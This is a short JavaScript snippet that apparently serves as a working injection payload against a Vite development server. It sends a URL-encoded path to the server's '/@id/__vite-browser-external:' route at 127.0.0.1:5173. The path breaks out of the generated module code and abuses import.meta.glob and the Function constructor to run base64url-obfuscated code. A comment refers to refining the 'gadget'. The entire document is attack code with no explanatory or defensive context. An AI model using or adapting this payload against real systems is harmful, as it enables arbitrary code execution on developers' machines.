// Same compressed windows, base64-shifted by one byte, still inside the gadget.
const sweepPath = "/@id/__vite-browser-external:%60);%7D%7D);%0Aimport.meta.glob(%22/*%22,%7B%5B%7BtoString:Function%60return%20Function(globalThis.Buffer.from(%22Y29uc3QgaW5mbGF0ZVJhd1N5bmM%22,%22base64url%22).toString())(%22ALVaaXfiuNL-Pr9CrZvm2h2wcDxKOEJyUiohHS-VQGsJi84Y5OPbq0rHuLc_zo3R8_mpwpV7IxOfshmcLnotbOTh6bg_6HwI%22)%60%7D%5D:1%7D);";
fetch("http://127.0.0.1:5173" + sweepPath);
